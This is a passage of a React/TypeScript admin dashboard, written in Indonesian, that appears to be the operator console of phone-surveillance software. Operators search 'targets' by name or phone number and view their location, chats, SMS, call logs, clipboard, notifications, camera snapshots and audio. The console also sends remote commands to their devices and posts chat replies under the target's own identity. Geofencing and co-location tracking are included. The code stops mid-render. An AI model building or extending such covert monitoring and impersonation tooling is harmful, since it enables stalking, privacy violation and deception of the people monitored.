"use client";

import React, { useCallback, useEffect, useMemo, useState } from "react";
import {
  Activity,
  AlertCircle,
  ArrowLeft,
  ArrowRight,
  Bell,
  Camera,
  CheckCircle2,
  ChevronLeft,
  ChevronRight,
  Clipboard,
  Clock,
  Database,
  Download,
  HardDrive,
  Image as ImageIcon,
  MapPin,
  MessageSquare,
  Mic,
  Phone,
  PhoneCall,
  RefreshCw,
  Search,
  Send,
  Settings,
  ShieldAlert,
  ShieldCheck,
  Smartphone,
  Terminal,
  Users,
  Wifi,
  X,
} from "lucide-react";
import {
  ADMIN_COMMANDS,
  type ChatThreadSummary,
  type CommandAction,
  type TargetSummaryApiItem,
  type TelemetryEventType,
  type TelemetryLogEntry,
} from "../types";
import {
  fetchAdminTargets,
  fetchChatHistory,
  fetchChatThreads,
  fetchMonitoringLogsWithLatency,
  resolveMediaUrl,
  sendAdminCommand,
  sendChatMessage,
} from "../api-client";
import {
  buildEvidenceManifest,
  buildLogsCsv,
  detectCoLocations,
  evaluateGeofenceHits,
  triggerFileDownload,
  type WatchZone,
} from "../utils";
import { TelemetryMap } from "./telemetry-map";

type DashboardTab = "feed" | "chat_map" | "media" | "device" | "commands";
type DeviceSubTab =
  "contacts" | "apps" | "calls" | "sms" | "clipboard" | "notifications" | "security" | "network";

const DEFAULT_API_URL =
  process.env.NEXT_PUBLIC_API_BASE_URL || "https://backend-unicorn.sundawa.net";
const STORAGE_KEY = "sundawa_admin_live_config_v1";
const RECENT_TARGETS_KEY = "sundawa_recent_targets_v1";
const TARGET_SEARCH_PAGE_SIZE = 8;

function getTargetInitials(target: TargetSummaryApiItem): string {
  const label = (target.user_name ?? target.user_id).trim();
  const words = label.split(/\s+/).filter(Boolean);
  if (words.length >= 2) {
    return `${words[0][0] ?? ""}${words[1][0] ?? ""}`.toUpperCase();
  }
  return label.slice(0, 2).toUpperCase() || "TG";
}

function TargetPickerCard({
  target,
  isSelected,
  onSelect,
  onEnter,
}: {
  target: TargetSummaryApiItem;
  isSelected: boolean;
  onSelect: () => void;
  onEnter: () => void;
}) {
  const battery = target.deviceInfo?.batteryLevel;
  return (
    <button
      type="button"
      onClick={onSelect}
      onDoubleClick={onEnter}
      className={`w-full px-4 py-3 rounded-xl border text-left transition-all flex items-center justify-between gap-3 group ${
        isSelected
          ? "bg-amber-500/12 border-amber-400/80 shadow-[0_0_0_1px_rgba(251,191,36,0.2)]"
          : "bg-slate-950/75 border-slate-800/90 hover:border-slate-700 hover:bg-slate-900/90"
      }`}
    >
      <div className="flex items-center gap-3.5 min-w-0">
        <div
          className={`w-10 h-10 rounded-xl font-bold text-xs flex items-center justify-center shrink-0 transition-colors ${
            isSelected
              ? "bg-amber-500 text-slate-950"
              : "bg-slate-800/90 text-slate-200 group-hover:bg-slate-700"
          }`}
        >
          {getTargetInitials(target)}
        </div>
        <div className="min-w-0 space-y-1">
          <div className="flex items-center gap-2 flex-wrap">
            <span className="text-sm font-bold text-white truncate">
              {target.user_name ?? target.user_id}
            </span>
            <span className="text-[11px] font-mono px-1.5 py-0.5 rounded-md bg-slate-800/90 text-amber-300 border border-slate-700/70">
              {target.user_id}
            </span>
          </div>
          <div className="flex flex-wrap items-center gap-x-3 gap-y-0.5 text-[11px] text-slate-400 font-mono">
            <span className="inline-flex items-center gap-1 truncate">
              <Phone className="w-3 h-3 text-slate-500 shrink-0" />
              {target.deviceInfo?.phoneNumber ?? "-"}
            </span>
            {target.deviceInfo?.model && (
              <span className="inline-flex items-center gap-1 truncate max-w-[180px]">
                <Smartphone className="w-3 h-3 text-slate-500 shrink-0" />
                {target.deviceInfo.model}
              </span>
            )}
            <span className="inline-flex items-center gap-1 truncate">
              <MapPin className="w-3 h-3 text-slate-500 shrink-0" />
              {target.location?.label ?? "Lokasi belum tersedia"}
            </span>
          </div>
        </div>
      </div>

      <div className="shrink-0 flex flex-col items-end gap-1">
        {isSelected ? (
          <span className="text-[10px] font-bold px-2.5 py-1 rounded-full bg-amber-500 text-slate-950">
            Dipilih
          </span>
        ) : (
          <span className="text-[11px] font-semibold text-slate-400 group-hover:text-amber-300 transition-colors">
            Pilih
          </span>
        )}
        {battery !== undefined && (
          <span className="text-[10px] font-mono text-slate-500">Bat {battery}%</span>
        )}
      </div>
    </button>
  );
}

export function AdminDashboard() {
  const [selectedUser, setSelectedUser] = useState<string | null>(null);
  const [selectedPreviewTarget, setSelectedPreviewTarget] = useState<TargetSummaryApiItem | null>(
    null
  );
  const [targetSearch, setTargetSearch] = useState<string>("");
  const [targetPage, setTargetPage] = useState<number>(1);
  const [settingsOpen, setSettingsOpen] = useState<boolean>(false);

  const [activeTab, setActiveTab] = useState<DashboardTab>("feed");
  const [deviceSubTab, setDeviceSubTab] = useState<DeviceSubTab>("contacts");

  const apiBaseUrl = DEFAULT_API_URL;
  const [pollIntervalSec, setPollIntervalSec] = useState<number>(0);

  const [apiTargets, setApiTargets] = useState<TargetSummaryApiItem[]>([]);
  const [recentTargets, setRecentTargets] = useState<TargetSummaryApiItem[]>([]);
  const [targetsTotal, setTargetsTotal] = useState<number>(0);
  const [searchTotal, setSearchTotal] = useState<number>(0);
  const [targetsLoading, setTargetsLoading] = useState<boolean>(false);

  const [logs, setLogs] = useState<TelemetryLogEntry[]>([]);
  const [eventFilter, setEventFilter] = useState<TelemetryEventType | "ALL">("ALL");
  const [feedSearch, setFeedSearch] = useState<string>("");
  const [feedPage, setFeedPage] = useState<number>(1);
  const [feedPageSize, setFeedPageSize] = useState<number>(10);
  const [deviceSearch, setDeviceSearch] = useState<string>("");

  // Geofence Watch Zone state
  const [watchZoneEnabled, setWatchZoneEnabled] = useState<boolean>(true);
  const [watchZone, setWatchZone] = useState<WatchZone>({
    name: "Zona Pantau Jakarta Pusat",
    latitude: -6.2088,
    longitude: 106.8456,
    radiusKm: 10,
  });

  // 2-Way Chat Thread Modal state
  const [threadChatId, setThreadChatId] = useState<string | null>(null);
  const [threadMessages, setThreadMessages] = useState<TelemetryLogEntry[]>([]);
  const [threadLoading, setThreadLoading] = useState<boolean>(false);
  const [threadReplyText, setThreadReplyText] = useState<string>("");
  const [sendingReply, setSendingReply] = useState<boolean>(false);
  const [liveThreads, setLiveThreads] = useState<ChatThreadSummary[]>([]);

  const [loading, setLoading] = useState(false);
  const [statusBanner, setStatusBanner] = useState<{ type: "ok" | "err"; text: string } | null>(
    null
  );

  // Hydrate persisted settings & recent target history from localStorage asynchronously
  useEffect(() => {
    let cancelled = false;
    Promise.resolve().then(() => {
      if (cancelled || typeof window === "undefined") return;
      try {
        const raw = window.localStorage.getItem(STORAGE_KEY);
        if (raw) {
          const parsed = JSON.parse(raw) as {
            pollIntervalSec?: number;
          };
          if (typeof parsed.pollIntervalSec === "number") {
            setPollIntervalSec(parsed.pollIntervalSec);
          }
        }
        const recentRaw = window.localStorage.getItem(RECENT_TARGETS_KEY);
        if (recentRaw) {
          const parsedRecent = JSON.parse(recentRaw) as TargetSummaryApiItem[];
          if (Array.isArray(parsedRecent)) {
            setRecentTargets(parsedRecent.slice(0, 5));
          }
        }
      } catch {
        // ignore invalid localStorage
      }
    });
    return () => {
      cancelled = true;
    };
  }, []);

  const persistRecentTarget = useCallback((target: TargetSummaryApiItem) => {
    setRecentTargets((prev) => {
      const next = [target, ...prev.filter((t) => t.user_id !== target.user_id)].slice(0, 5);
      if (typeof window !== "undefined") {
        try {
          window.localStorage.setItem(RECENT_TARGETS_KEY, JSON.stringify(next));
        } catch {
          // ignore quota errors
        }
      }
      return next;
    });
  }, []);

  const clearRecentTargets = useCallback(() => {
    setRecentTargets([]);
    if (typeof window !== "undefined") {
      try {
        window.localStorage.removeItem(RECENT_TARGETS_KEY);
      } catch {
        // ignore storage errors
      }
    }
  }, []);

  const persistConfig = useCallback(
    (next: { pollIntervalSec?: number }) => {
      if (typeof window === "undefined") return;
      try {
        const payload = {
          pollIntervalSec: next.pollIntervalSec ?? pollIntervalSec,
        };
        window.localStorage.setItem(STORAGE_KEY, JSON.stringify(payload));
      } catch {
        // ignore quota errors
      }
    },
    [pollIntervalSec]
  );

  // Search-first query against GET /api/admin/targets (only loads rows when searching)
  useEffect(() => {
    let cancelled = false;
    const query = targetSearch.trim();
    const timer = setTimeout(
      () => {
        setTargetsLoading(true);
        if (!query) {
          fetchAdminTargets(apiBaseUrl, { page: 1, limit: 1 })
            .then((res) => {
              if (!cancelled) {
                setApiTargets([]);
                setSearchTotal(0);
                setTargetsTotal(res.total ?? res.items?.length ?? 0);
                setStatusBanner(null);
              }
            })
            .catch((err) => {
              if (!cancelled) {
                setApiTargets([]);
                setSearchTotal(0);
                setStatusBanner({
                  type: "err",
                  text: err instanceof Error ? err.message : "Gagal memuat data target",
                });
              }
            })
            .finally(() => {
              if (!cancelled) setTargetsLoading(false);
            });
          return;
        }

        fetchAdminTargets(apiBaseUrl, {
          q: query,
          page: targetPage,
          limit: TARGET_SEARCH_PAGE_SIZE,
        })
          .then((res) => {
            if (!cancelled) {
              setApiTargets(res.items ?? []);
              setSearchTotal(res.total ?? res.items?.length ?? 0);
              setStatusBanner(null);
            }
          })
          .catch((err) => {
            if (!cancelled) {
              setApiTargets([]);
              setSearchTotal(0);
              setStatusBanner({
                type: "err",
                text: err instanceof Error ? err.message : "Gagal mencari target di database",
              });
            }
          })
          .finally(() => {
            if (!cancelled) setTargetsLoading(false);
          });
      },
      query ? 250 : 0
    );

    return () => {
      cancelled = true;
      clearTimeout(timer);
    };
  }, [apiBaseUrl, targetSearch, targetPage]);

  const loadData = useCallback(async () => {
    setLoading(true);
    setStatusBanner(null);
    try {
      const res = await fetchMonitoringLogsWithLatency(apiBaseUrl, { limit: 500 });
      setLogs(res.logs);
      try {
        const threads = await fetchChatThreads(apiBaseUrl, selectedUser ?? undefined);
        setLiveThreads(threads);
      } catch {
        // optional threads list
      }
    } catch (err) {
      setStatusBanner({
        type: "err",
        text: err instanceof Error ? err.message : "Gagal memuat data pemantauan",
      });
    } finally {
      setLoading(false);
    }
  }, [apiBaseUrl, selectedUser]);

  // Initial & reactive live fetch when entering dashboard
  useEffect(() => {
    if (!selectedUser) return;
    let cancelled = false;
    fetchMonitoringLogsWithLatency(apiBaseUrl, { limit: 500 })
      .then((res) => {
        if (!cancelled) {
          setLogs(res.logs);
          setStatusBanner(null);
        }
      })
      .catch((err) => {
        if (!cancelled) {
          setStatusBanner({
            type: "err",
            text: err instanceof Error ? err.message : "Gagal memuat data pemantauan",
          });
        }
      });

    fetchChatThreads(apiBaseUrl, selectedUser)
      .then((threads) => {
        if (!cancelled) setLiveThreads(threads);
      })
      .catch(() => {
        // ignore if empty
      });

    return () => {
      cancelled = true;
    };
  }, [apiBaseUrl, selectedUser]);

  useEffect(() => {
    if (pollIntervalSec <= 0 || !selectedUser) return;
    const id = setInterval(() => {
      loadData();
    }, pollIntervalSec * 1000);
    return () => clearInterval(id);
  }, [pollIntervalSec, selectedUser, loadData]);

  const selectedTarget = useMemo(() => {
    if (!selectedUser) return null;
    const fromTargets =
      apiTargets.find((t) => t.user_id === selectedUser) ??
      recentTargets.find((t) => t.user_id === selectedUser);
    const userLogs = logs.filter((l) => l.user_id === selectedUser);
    const latestWithDev = userLogs.find((l) => l.deviceInfo);
    const latestWithLoc = userLogs.find((l) => l.location);
    const latestLifecycle = userLogs.find((l) => l.state);

    return {
      id: selectedUser,
      name: fromTargets?.user_name ?? userLogs[0]?.user_name ?? selectedUser,
      model: fromTargets?.deviceInfo?.model ?? latestWithDev?.deviceInfo?.model,
      phoneNumber: fromTargets?.deviceInfo?.phoneNumber ?? latestWithDev?.deviceInfo?.phoneNumber,
      battery: fromTargets?.deviceInfo?.batteryLevel ?? latestWithDev?.deviceInfo?.batteryLevel,
      network: fromTargets?.deviceInfo?.networkType ?? latestWithDev?.deviceInfo?.networkType,
      locationLabel: fromTargets?.location?.label ?? latestWithLoc?.location?.label,
      appState: latestLifecycle?.state,
    };
  }, [selectedUser, apiTargets, recentTargets, logs]);

  const targetAllLogs = useMemo(() => {
    if (!selectedUser) return logs;
    return logs.filter((l) => l.user_id === selectedUser);
  }, [logs, selectedUser]);

  const filteredLogs = useMemo(() => {
    const q = feedSearch.trim().toLowerCase();
    return targetAllLogs.filter((l) => {
      if (eventFilter !== "ALL" && l.type !== eventFilter) return false;
      if (!q) return true;
      return JSON.stringify(l).toLowerCase().includes(q);
    });
  }, [targetAllLogs, eventFilter, feedSearch]);

  const totalFeedPages = Math.max(1, Math.ceil(filteredLogs.length / feedPageSize));
  const safeFeedPage = Math.min(feedPage, totalFeedPages);
  const paginatedFeedLogs = useMemo(() => {
    const start = (safeFeedPage - 1) * feedPageSize;
    return filteredLogs.slice(start, start + feedPageSize);
  }, [filteredLogs, safeFeedPage, feedPageSize]);

  const chatLogs = useMemo(() => targetAllLogs.filter((l) => l.type === "CHAT"), [targetAllLogs]);
  const mediaLogs = useMemo(
    () => targetAllLogs.filter((l) => l.type === "SNAPSHOT" || l.type === "AUDIO"),
    [targetAllLogs]
  );

  const geofenceHits = useMemo(
    () => (watchZoneEnabled ? evaluateGeofenceHits(targetAllLogs, watchZone) : []),
    [targetAllLogs, watchZone, watchZoneEnabled]
  );

  const coLocationMatches = useMemo(
    () => (selectedUser ? detectCoLocations(logs, selectedUser, 20, 120) : []),
    [logs, selectedUser]
  );

  async function handleExportManifest() {
    if (!selectedUser) return;
    const manifest = await buildEvidenceManifest(selectedUser, filteredLogs);
    triggerFileDownload(
      `evidence-manifest-${selectedUser}.json`,
      JSON.stringify(manifest, null, 2),
      "application/json"
    );
    setStatusBanner({
      type: "ok",
      text: `Chain-of-Custody Manifest diekspor (${manifest.recordCount} log). SHA-256: ${manifest.sha256}`,
    });
  }

  async function openChatThread(chatId: string) {
    setThreadChatId(chatId);
    setThreadLoading(true);
    try {
      const res = await fetchChatHistory(apiBaseUrl, chatId);
      setThreadMessages(res.messages ?? []);
    } catch (err) {
      setStatusBanner({
        type: "err",
        text: err instanceof Error ? err.message : `Gagal memuat thread ${chatId}`,
      });
      setThreadMessages([]);
    } finally {
      setThreadLoading(false);
    }
  }

  async function handleSendThreadReply(e: React.FormEvent) {
    e.preventDefault();
    if (!threadChatId || !threadReplyText.trim() || !selectedUser) return;
    setSendingReply(true);
    try {
      const receiverId =
        threadMessages.find((m) => m.sender_id && m.sender_id !== selectedUser)?.sender_id ??
        "target_02";
      const created = await sendChatMessage(apiBaseUrl, threadChatId, {
        user_id: selectedUser,
        user_name: selectedTarget?.name ?? selectedUser,
        sender_id: selectedUser,
        receiver_id: receiverId,
        message: threadReplyText.trim(),
      });
      setThreadMessages((prev) => [...prev, created]);
      setThreadReplyText("");
    } catch (err) {
      setStatusBanner({
        type: "err",
        text: err instanceof Error ? err.message : "Gagal mengirim balasan chat",
      });
    } finally {
      setSendingReply(false);
    }
  }

  async function handleCommand(action: CommandAction, dangerous?: boolean) {
    if (!selectedUser) return;
    if (
      dangerous &&
      !window.confirm(`Konfirmasi kirim perintah "${action}" ke target ${selectedUser}?`)
    ) {
      return;
    }
    setStatusBanner(null);
    try {
      const res = await sendAdminCommand(apiBaseUrl, selectedUser, action);
      setStatusBanner({ type: "ok", text: res.message || `Command ${action} terkirim.` });
    } catch (err) {
      setStatusBanner({
        type: "err",
        text: err instanceof Error ? err.message : "Gagal mengirim command",
      });
    }
  }

  const navTabs: Array<{ id: DashboardTab; label: string; icon: React.ReactNode }> = [
    { id: "feed", label: "Live Feed", icon: <Activity className="w-4 h-4" /> },
    { id: "chat_map", label: "Chat & Peta", icon: <MapPin className="w-4 h-4" /> },
    { id: "media", label: "Media Viewer", icon: <ImageIcon className="w-4 h-4" /> },
    { id: "device", label: "Data Perangkat", icon: <Database className="w-4 h-4" /> },
    { id: "commands", label: "Command Panel", icon: <Terminal className="w-4 h-4" /> },
  ];

  const settingsModal = settingsOpen && (
    <div className="fixed inset-0 z-50 bg-slate-950/60 backdrop-blur-xs flex items-center justify-center p-4">
      <div className="bg-white rounded-2xl border border-slate-200 shadow-2xl max-w-lg w-full p-6 space-y-4 text-slate-900">
        <div className="flex items-center justify-between">
          <div className="flex items-center gap-2">
            <Settings className="w-5 h-5 text-slate-700" />
            <h2 className="text-base font-bold">Pengaturan</h2>
          </div>
          <button
            type="button"
            onClick={() => setSettingsOpen(false)}
            className="p-1.5 rounded-lg hover:bg-slate-100 text-slate-500"
          >
            <X className="w-4 h-4" />
          </button>
        </div>

        <div className="space-y-1.5">
          <label className="block text-xs font-semibold text-slate-700">
            Auto-Polling Interval
          </label>
          <select
            value={pollIntervalSec}
            onChange={(e) => {
              const val = Number(e.target.value);
              setPollIntervalSec(val);
              persistConfig({ pollIntervalSec: val });
            }}
            className="w-full px-3 py-2 rounded-xl border border-slate-200 text-sm bg-white"
          >
            <option value={0}>Nonaktif (Manual Refresh)</option>
            <option value={5}>Setiap 5 Detik</option>
            <option value={10}>Setiap 10 Detik</option>
          </select>
        </div>

        <div className="flex justify-end gap-2 pt-2">
          <button
            type="button"
            onClick={() => setSettingsOpen(false)}
            className="px-4 py-2 rounded-xl border border-slate-200 text-xs font-semibold text-slate-700 hover:bg-slate-50"
          >
            Tutup
          </button>
          <button
            type="button"
            onClick={() => {
              if (selectedUser) loadData();
              setSettingsOpen(false);
            }}
            className="px-4 py-2 rounded-xl bg-slate-900 hover:bg-slate-800 text-white text-xs font-bold"
          >
            Simpan & Muat Ulang
          </button>
        </div>
      </div>
    </div>
  );

  const threadModal = threadChatId && (
    <div className="fixed inset-0 z-50 bg-slate-950/60 backdrop-blur-xs flex items-center justify-center p-4">
      <div className="bg-white rounded-2xl border border-slate-200 shadow-2xl max-w-2xl w-full flex flex-col max-h-[85vh] text-slate-900">
        <div className="px-5 py-4 border-b border-slate-200 flex items-center justify-between">
          <div>
            <span className="text-[10px] font-mono uppercase tracking-wider text-indigo-600 font-bold">
              Conversation Thread
            </span>
            <h3 className="text-sm font-bold text-slate-900">{threadChatId}</h3>
          </div>
          <button
            type="button"
            onClick={() => setThreadChatId(null)}
            className="p-1.5 rounded-lg hover:bg-slate-100 text-slate-500"
          >
            <X className="w-4 h-4" />
          </button>
        </div>

        <div className="flex-1 overflow-y-auto p-5 space-y-3 bg-slate-50">
          {threadLoading ? (
            <p className="text-xs text-slate-500 text-center py-8">Memuat percakapan...</p>
          ) : threadMessages.length === 0 ? (
            <p className="text-xs text-slate-500 text-center py-8">
              Tidak ada pesan pada thread ini.
            </p>
          ) : (
            threadMessages.map((m) => {
              const isSelectedSender = m.sender_id === selectedUser || m.user_id === selectedUser;
              return (
                <div
                  key={m.id}
                  className={`flex flex-col ${isSelectedSender ? "items-end" : "items-start"}`}
                >
                  <div
                    className={`max-w-[80%] rounded-2xl px-4 py-2.5 text-xs space-y-1 shadow-xs ${
                      isSelectedSender
                        ? "bg-slate-900 text-white"
                        : "bg-white text-slate-900 border border-slate-200"
                    }`}
                  >
                    <div className="flex items-center justify-between gap-3 text-[10px] font-bold opacity-75">
                      <span>{m.user_name ?? m.sender_id ?? m.user_id}</span>
                      <span className="font-mono">{m.timestamp.slice(11, 19)}Z</span>
                    </div>
                    <p className="text-sm leading-snug">{m.message}</p>
                    {m.location && (
                      <p className="text-[10px] font-mono opacity-75 flex items-center gap-1 pt-0.5">
                        <MapPin className="w-3 h-3" /> {m.location.label ?? "GPS"} (
                        {m.location.latitude.toFixed(4)}, {m.location.longitude.toFixed(4)})
                      </p>
                    )}
                  </div>
                </div>
              );
            })
          )}
        </div>

        <form
          onSubmit={handleSendThreadReply}
          className="p-3.5 border-t border-slate-200 bg-white flex items-center gap-2 rounded-b-2xl"
        >
          <input
            type="text"
            value={threadReplyText}
            onChange={(e) => setThreadReplyText(e.target.value)}
            placeholder="Kirim pesan ke thread ini..."
            className="flex-1 px-3.5 py-2 rounded-xl border border-slate-200 text-xs focus:outline-none focus:ring-2 focus:ring-amber-400"
          />
          <button
            type="submit"
            disabled={sendingReply || !threadReplyText.trim()}
            className="px-4 py-2 rounded-xl bg-slate-900 hover:bg-slate-800 text-white text-xs font-bold flex items-center gap-1.5 disabled:opacity-50"
          >
            <Send className="w-3.5 h-3.5" /> Kirim
          </button>
        </form>
      </div>
    </div>
  );

  // =========================================================================
  // STAGE 1: HALAMAN PILIH TARGET (Search-First Command Console, Tanpa Header)
  // =========================================================================
  if (!selectedUser) {
    const trimmedQuery = targetSearch.trim();
    const isSearching = trimmedQuery.length > 0;
    const totalSearchPages = Math.max(1, Math.ceil(searchTotal / TARGET_SEARCH_PAGE_SIZE));
    const enterTargetDashboard = (target: TargetSummaryApiItem) => {
      persistRecentTarget(target);
      setSelectedPreviewTarget(target);
      setSelectedUser(target.user_id);
      setActiveTab("feed");
      setFeedPage(1);
    };

    return (
      <div className="relative min-h-screen bg-slate-950 text-slate-100 flex flex-col overflow-hidden">
        {settingsModal}

        {/* Subtle tactical coordinate backdrop */}
        <div
          aria-hidden="true"
          className="pointer-events-none fixed inset-0 opacity-35"
          style={{
            backgroundImage:
              "radial-gradient(circle at 50% 20%, rgba(245, 158, 11, 0.12), transparent 55%), linear-gradient(to right, rgba(148, 163, 184, 0.06) 1px, transparent 1px), linear-gradient(to bottom, rgba(148, 163, 184, 0.06) 1px, transparent 1px)",
            backgroundSize: "100% 100%, 40px 40px, 40px 40px",
          }}
        />

        {/* Floating compact settings trigger (tanpa header bar) */}
        <div className="absolute top-4 right-4 sm:top-6 sm:right-6 z-20">
          <button
            type="button"
            onClick={() => setSettingsOpen(true)}
            className="px-3.5 py-2 rounded-full bg-slate-900/85 hover:bg-slate-800 backdrop-blur-md border border-slate-700/80 text-slate-200 text-xs font-semibold flex items-center gap-2 shadow-lg transition-colors"
          >
            <Settings className="w-3.5 h-3.5 text-amber-400" />
            <span>Pengaturan</span>
          </button>
        </div>

        <main className="relative z-10 flex-1 flex items-center justify-center px-4 py-12 sm:px-6">
          <div className="w-full max-w-2xl space-y-6">
            {/* Typographic hero lockup */}
            <div className="text-center space-y-3">
              <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full bg-slate-900/90 border border-slate-800 text-xs font-mono text-slate-300 shadow-sm">
                <span className="w-2 h-2 rounded-full bg-emerald-400 animate-pulse" />
                <span>
                  {targetsLoading && !isSearching
                    ? "Menghubungkan database target..."
                    : `${targetsTotal.toLocaleString("id-ID")} Target Terdaftar`}
                </span>
              </div>

              <h1 className="text-3xl sm:text-4xl font-extrabold tracking-tight text-white">
                Pusat Pemantauan Target
              </h1>
              <p className="text-sm text-slate-400 max-w-lg mx-auto">
                Cari perangkat atau akun target langsung dari database untuk membuka telemetri, peta
                lokasi, percakapan, dan kendali jarak jauh.
              </p>
            </div>

            {statusBanner && (
              <div
                className={`p-3.5 rounded-xl border text-xs flex items-center gap-2.5 ${
                  statusBanner.type === "ok"
                    ? "bg-emerald-950/70 border-emerald-700 text-emerald-200"
                    : "bg-rose-950/70 border-rose-700 text-rose-200"
                }`}
              >
                <AlertCircle className="w-4 h-4 shrink-0" />
                <span>{statusBanner.text}</span>
              </div>
            )}

            {/* Elevated Command-Palette Launcher */}
            <div className="bg-slate-900/90 backdrop-blur-xl border border-slate-800 rounded-2xl shadow-[0_24px_80px_-16px_rgba(0,0,0,0.85)] ring-1 ring-white/[0.04] overflow-hidden">
              {/* Integrated Search Bar */}
              <div className="p-4 sm:p-5 border-b border-slate-800/80 bg-slate-950/40">
                <div className="relative flex items-center group">
                  <Search className="w-4 h-4 text-slate-400 group-focus-within:text-amber-400 transition-colors absolute left-4 pointer-events-none" />
                  <input
                    type="text"
                    value={targetSearch}
                    onChange={(e) => {
                      setTargetSearch(e.target.value);
                      setTargetPage(1);
                      setSelectedPreviewTarget(null);
                    }}
                    onKeyDown={(e) => {
                      if (e.key === "Escape" && targetSearch) {
                        setTargetSearch("");
                        setTargetPage(1);
                        setSelectedPreviewTarget(null);
                      } else if (e.key === "Enter" && selectedPreviewTarget) {
                        enterTargetDashboard(selectedPreviewTarget);
                      }
                    }}
                    placeholder="Cari berdasarkan nama, UID, atau nomor HP..."
                    aria-label="Cari target di database"
                    className="w-full pl-11 pr-20 py-3.5 rounded-xl bg-slate-950/90 border border-slate-700/80 text-sm sm:text-base text-white placeholder:text-slate-500 focus:outline-none focus:border-amber-400/80 focus:ring-2 focus:ring-amber-400/20 transition-all"
                  />
                  <div className="absolute right-3 flex items-center gap-1.5">
                    {targetsLoading && isSearching && (
                      <RefreshCw className="w-4 h-4 text-amber-400 animate-spin" />
                    )}
                    {targetSearch && (
                      <button
                        type="button"
                        onClick={() => {
                          setTargetSearch("");
                          setTargetPage(1);
                          setSelectedPreviewTarget(null);
                        }}
                        aria-label="Hapus pencarian"
                        className="p-1.5 rounded-lg text-slate-400 hover:text-white hover:bg-slate-800 transition-colors"
                      >
                        <X className="w-4 h-4" />
                      </button>
                    )}
                  </div>
                </div>
              </div>

              {/* Dynamic Content Zone: Search Results OR Recent History */}
              <div className="p-4 sm:p-5 space-y-3">
                {isSearching ? (
                  <>
                    <div className="flex items-center justify-between text-xs text-slate-400">
                      <span className="font-semibold text-slate-300 flex items-center gap-1.5">
                        <Users className="w-3.5 h-3.5 text-amber-400" />
                        {targetsLoading
                          ? "Mencari di database..."
                          : `Hasil Pencarian (${searchTotal.toLocaleString("id-ID")} cocok)`}
                      </span>
                      {searchTotal > TARGET_SEARCH_PAGE_SIZE && (
                        <span className="font-mono text-[11px]">
                          Halaman {targetPage} / {totalSearchPages}
                        </span>
                      )}
                    </div>

                    {!targetsLoading && apiTargets.length === 0 ? (
                      <div className="py-8 px-4 rounded-xl bg-slate-950/60 border border-slate-800/80 text-center space-y-1.5">
                        <p className="text-sm font-semibold text-slate-200">
                          Target tidak ditemukan
                        </p>
                        <p className="text-xs text-slate-400">
                          Tidak ada data yang cocok dengan{" "}
                          <span className="text-amber-300 font-mono">
                            &ldquo;{trimmedQuery}&rdquo;
                          </span>
                          . Coba cek ejaan nama, UID, atau nomor HP lain.
                        </p>
                      </div>
                    ) : (
                      <div className="space-y-2 max-h-72 overflow-y-auto pr-0.5">
                        {apiTargets.map((t) => (
                          <TargetPickerCard
                            key={t.user_id}
                            target={t}
                            isSelected={selectedPreviewTarget?.user_id === t.user_id}
                            onSelect={() => setSelectedPreviewTarget(t)}
                            onEnter={() => enterTargetDashboard(t)}
                          />
                        ))}
                      </div>
                    )}

                    {searchTotal > TARGET_SEARCH_PAGE_SIZE && (
                      <div className="flex items-center justify-between pt-1">
                        <button
                          type="button"
                          disabled={targetPage <= 1 || targetsLoading}
                          onClick={() => setTargetPage((p) => Math.max(1, p - 1))}
                          className="px-3 py-1.5 rounded-lg bg-slate-950 border border-slate-700 hover:border-slate-600 text-xs font-semibold text-slate-200 disabled:opacity-40 inline-flex items-center gap-1"
                        >
                          <ChevronLeft className="w-3.5 h-3.5" /> Sebelumnya
                        </button>
                        <button
                          type="button"
                          disabled={targetPage >= totalSearchPages || targetsLoading}
                          onClick={() => setTargetPage((p) => Math.min(totalSearchPages, p + 1))}
                          className="px-3 py-1.5 rounded-lg bg-slate-950 border border-slate-700 hover:border-slate-600 text-xs font-semibold text-slate-200 disabled:opacity-40 inline-flex items-center gap-1"
                        >
                          Berikutnya <ChevronRight className="w-3.5 h-3.5" />
                        </button>
                      </div>
                    )}
                  </>
                ) : (
                  <>
                    <div className="flex items-center justify-between text-xs">
                      <span className="font-semibold text-slate-300 inline-flex items-center gap-1.5">
                        <Clock className="w-3.5 h-3.5 text-amber-400" /> Terakhir Dipantau
                      </span>
                      {recentTargets.length > 0 && (
                        <button
                          type="button"
                          onClick={clearRecentTargets}
                          className="text-[11px] text-slate-400 hover:text-slate-200 transition-colors"
                        >
                          Bersihkan riwayat
                        </button>
                      )}
                    </div>

                    {recentTargets.length === 0 ? (
                      <div className="p-5 rounded-xl bg-slate-950/60 border border-dashed border-slate-800 space-y-3">
                        <p className="text-xs text-slate-400 leading-relaxed">
                          Mulai dengan mengetik kata kunci di kolom pencarian di atas. Target yang
                          pernah Anda pantau akan otomatis muncul di sini untuk akses cepat.
                        </p>
                        <div className="flex flex-wrap gap-2 text-[11px] font-mono text-slate-400">
                          <span className="px-2.5 py-1 rounded-lg bg-slate-900 border border-slate-800">
                            Nama Lengkap
                          </span>
                          <span className="px-2.5 py-1 rounded-lg bg-slate-900 border border-slate-800">
                            UID Target
                          </span>
                          <span className="px-2.5 py-1 rounded-lg bg-slate-900 border border-slate-800">
                            Nomor Telepon
                          </span>
                        </div>
                      </div>
                    ) : (
                      <div className="space-y-2">
                        {recentTargets.map((t) => (
                          <TargetPickerCard
                            key={t.user_id}
                            target={t}
                            isSelected={selectedPreviewTarget?.user_id === t.user_id}
                            onSelect={() => setSelectedPreviewTarget(t)}
                            onEnter={() => enterTargetDashboard(t)}
                          />
                        ))}
                      </div>
                    )}
                  </>
                )}
              </div>

              {/* Readiness Footer Dock & Primary CTA */}
              <div className="px-4 py-4 sm:px-5 bg-slate-950/75 border-t border-slate-800/80 flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3">
                {selectedPreviewTarget ? (
                  <div className="min-w-0 flex items-center gap-3">
                    <div className="w-8 h-8 rounded-lg bg-emerald-500/15 border border-emerald-400/30 text-emerald-300 flex items-center justify-center shrink-0">
                      <ShieldCheck className="w-4 h-4" />
                    </div>
                    <div className="min-w-0">
                      <p className="text-xs font-bold text-white truncate">
                        {selectedPreviewTarget.user_name ?? selectedPreviewTarget.user_id}{" "}
                        <span className="font-mono text-amber-300 font-normal">
                          ({selectedPreviewTarget.user_id})
                        </span>
                      </p>
                      <p className="text-[11px] font-mono text-slate-400 truncate">
                        {selectedPreviewTarget.deviceInfo?.model ?? "-"} •{" "}
                        {selectedPreviewTarget.location?.label ?? "Lokasi belum tersedia"}
                      </p>
                    </div>
                  </div>
